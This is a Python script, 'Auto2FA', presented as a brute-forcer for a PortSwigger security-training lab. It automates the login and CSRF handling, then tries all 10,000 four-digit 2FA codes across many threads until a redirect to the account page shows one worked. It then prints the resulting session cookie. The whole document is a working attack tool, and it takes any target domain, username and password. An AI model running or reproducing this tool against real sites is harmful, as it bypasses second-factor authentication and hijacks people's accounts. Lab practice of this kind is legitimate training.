#!/usr/bin/env python3
import requests
import warnings
from requests.packages.urllib3.exceptions import InsecureRequestWarning
warnings.simplefilter("ignore", InsecureRequestWarning)
import argparse
import signal
import sys
import os
import threading
from bs4 import BeautifulSoup
from colorama import Fore, Style, init
from concurrent.futures import ThreadPoolExecutor, as_completed

# -------------------------
# Banner
# -------------------------
BANNER = r"""
   ____   ____      _   _    ____                 
  |  _ \ | __ )    | | | |  / ___|   ___   _ __  
  | | | ||  _ \    | |_| | | |      / _ \ | '_ \ 
  | |_| || |_) |   |  _  | | |___  |  __/ | | | |
  |____/ |____/    |_| |_|  \____|  \___| |_| |_|

        🔑 Auto2FA - PortSwigger Lab Brute Forcer
"""

# -------------------------
# Globals
# -------------------------
stop_all = False
found_code = None
found_response = None
stop_event = threading.Event()  # for Ctrl+C fast stop
timeout_counter_lock = threading.Lock()
timeout_counter = 0
TIMEOUT_THRESHOLD = 10  # consecutive timeouts before exit

# -------------------------
# Helper functions
# -------------------------
def extract_csrf(html_text):
    soup = BeautifulSoup(html_text, "html.parser")
    tag = soup.find("input", {"name": "csrf"})
    return tag["value"] if tag else None

def log(msg, color=Fore.WHITE, style=""):
    if ARGS.colorful:
        msg = color + (Style.BRIGHT if style == "bold" else "") + msg
    print("\r" + msg, end="", flush=True)

def verbose_log(msg, color=Fore.WHITE):
    if ARGS.verbose:
        if ARGS.colorful:
            print(color + msg)
        else:
            print(msg)

def check_timeout(exc):
    global timeout_counter
    if isinstance(exc, requests.exceptions.RequestException):
        with timeout_counter_lock:
            timeout_counter += 1
            if timeout_counter >= TIMEOUT_THRESHOLD:
                print(Fore.RED + f"\n[!] {TIMEOUT_THRESHOLD} consecutive request timeouts, exiting!")
                os._exit(1)
    else:
        with timeout_counter_lock:
            timeout_counter = 0  # reset if success

# -------------------------
# Step functions
# -------------------------
def step1_get_login():
    if stop_event.is_set():
        return None, None
    try:
        r = requests.get(f"{ARGS.domain}/login", proxies=PROXIES, timeout=10, verify=False)
        check_timeout(None)
        sess = r.cookies.get("session")
        csrf = extract_csrf(r.text)
        verbose_log(f"[Step1] Session={sess}, CSRF={csrf}", Fore.CYAN)
        return sess, csrf
    except requests.exceptions.RequestException as e:
        check_timeout(e)
        return None, None

def step2_post_login(session, csrf):
    if stop_event.is_set():
        return None
    try:
        data = {"csrf": csrf, "username": ARGS.username, "password": ARGS.password}
        r = requests.post(
            f"{ARGS.domain}/login",
            data=data,
            cookies={"session": session},
            allow_redirects=False,
            proxies=PROXIES,
            timeout=10,
            verify=False,
        )
        check_timeout(None)
        new_sess = r.cookies.get("session")
        verbose_log(f"[Step2] New Session={new_sess}", Fore.GREEN)
        return new_sess
    except requests.exceptions.RequestException as e:
        check_timeout(e)
        return None

def step3_get_login2(session):
    if stop_event.is_set():
        return None
    try:
        r = requests.get(f"{ARGS.domain}/login2", cookies={"session": session}, proxies=PROXIES, timeout=10, verify=False)
        check_timeout(None)
        csrf2 = extract_csrf(r.text)
        verbose_log(f"[Step3] 2FA CSRF={csrf2}", Fore.MAGENTA)
        return csrf2
    except requests.exceptions.RequestException as e:
        check_timeout(e)
        return None

def step4_post_login2(session, csrf2, code):
    if stop_event.is_set():
        return None
    try:
        data = {"csrf": csrf2, "mfa-code": code}
        r = requests.post(
            f"{ARGS.domain}/login2",
            data=data,
            cookies={"session": session},
            allow_redirects=False,
            proxies=PROXIES,
            timeout=10,
            verify=False,
        )
        check_timeout(None)
        verbose_log(f"[Step4] Tried code={code} -> Status={r.status_code}", Fore.YELLOW)
        return r
    except requests.exceptions.RequestException as e:
        check_timeout(e)
        return None

# -------------------------
# Worker (each thread)
# -------------------------
def try_codes(code_range):
    global stop_all, found_code, found_response
    for code in code_range:
        if stop_all or stop_event.is_set():
            return None

        sess, csrf = step1_get_login()
        if not sess or not csrf:
            continue
        sess = step2_post_login(sess, csrf)
        csrf2 = step3_get_login2(sess)
        if not csrf2:
            continue

        code_str = str(code).zfill(4)
        r = step4_post_login2(sess, csrf2, code_str)
        if not r:
            continue

        if not ARGS.verbose:
            log(f"Tried code={code_str} -> Status={r.status_code}", Fore.YELLOW)

        # Success check
        if r.status_code == 302 and "/my-account" in r.headers.get("Location", ""):
            stop_all = True
            found_code = code_str
            found_response = {
                "session": r.cookies.get("session"),
                "location": r.headers.get("Location"),
                "status": r.status_code
            }
            return r

# -------------------------
# Ctrl+C handler
# -------------------------
def handle_sigint(sig, frame):
    print(Fore.RED + "\n[!] Ctrl+C detected, shutting down immediately!")
    stop_event.set()
    os._exit(1)

# -------------------------
# Main brute logic
# -------------------------
def brute_force():
    global stop_all
    codes = range(0, 10000)

    while True:
        with ThreadPoolExecutor(max_workers=ARGS.threads) as executor:
            futures = []
            chunk_size = 2  # only 2 codes per thread
            for i in range(0, len(codes), chunk_size):
                chunk = codes[i : i + chunk_size]
                futures.append(executor.submit(try_codes, chunk))

            for f in as_completed(futures):
                if found_code:
                    # print success in green
                    if ARGS.colorful:
                        print(f"\n{Fore.GREEN}[SUCCESS] Cracked 2FA code={found_code}")
                        print(f"{Fore.WHITE}Session: {Fore.BLUE}{found_response['session']}")
                        print(f"{Fore.WHITE}Location: {Fore.BLUE}{found_response['location']}")
                        print(f"{Fore.WHITE}Status: {Fore.BLUE}{found_response['status']}")
                    else:
                        print(f"\n[SUCCESS] Cracked 2FA code={found_code}")
                        print(f"Session: {found_response['session']}")
                        print(f"Location: {found_response['location']}")
                        print(f"Status: {found_response['status']}")
                    os._exit(0)

        if not ARGS.keep_alive:
            print("\n[!] Finished all attempts without success.")
            return
        else:
            print("\n[!] Restarting brute-force from 0000 again (keep-alive mode).")

# -------------------------
# CLI parsing
# -------------------------
def parse_args():
    parser = argparse.ArgumentParser(description="Auto2FA Brute Forcer")
    parser.add_argument("-d", "--domain", required=True, help="Target domain (e.g., https://example.com)")
    parser.add_argument("-u", "--username", required=True, help="Username")
    parser.add_argument("-p", "--password", required=True, help="Password")
    parser.add_argument("-x", "--proxy", help="HTTP/HTTPS/SOCKS5 proxy (e.g., http://127.0.0.1:8080)")
    parser.add_argument("-c", "--colorful", action="store_true", help="Enable colorful logs")
    parser.add_argument("-v", "--verbose", action="store_true", help="Enable verbose logs")
    parser.add_argument("-ka", "--keep-alive", action="store_true", help="Keep trying until success")
    parser.add_argument("-t", "--threads", type=int, default=10, help="Number of threads (default 10)")
    return parser.parse_args()

# -------------------------
# Entrypoint
# -------------------------
if __name__ == "__main__":
    signal.signal(signal.SIGINT, handle_sigint)
    init(autoreset=True)
    print(Fore.CYAN + Style.BRIGHT + BANNER)
    ARGS = parse_args()
    PROXIES = {"http": ARGS.proxy, "https": ARGS.proxy} if ARGS.proxy else None
    brute_force()

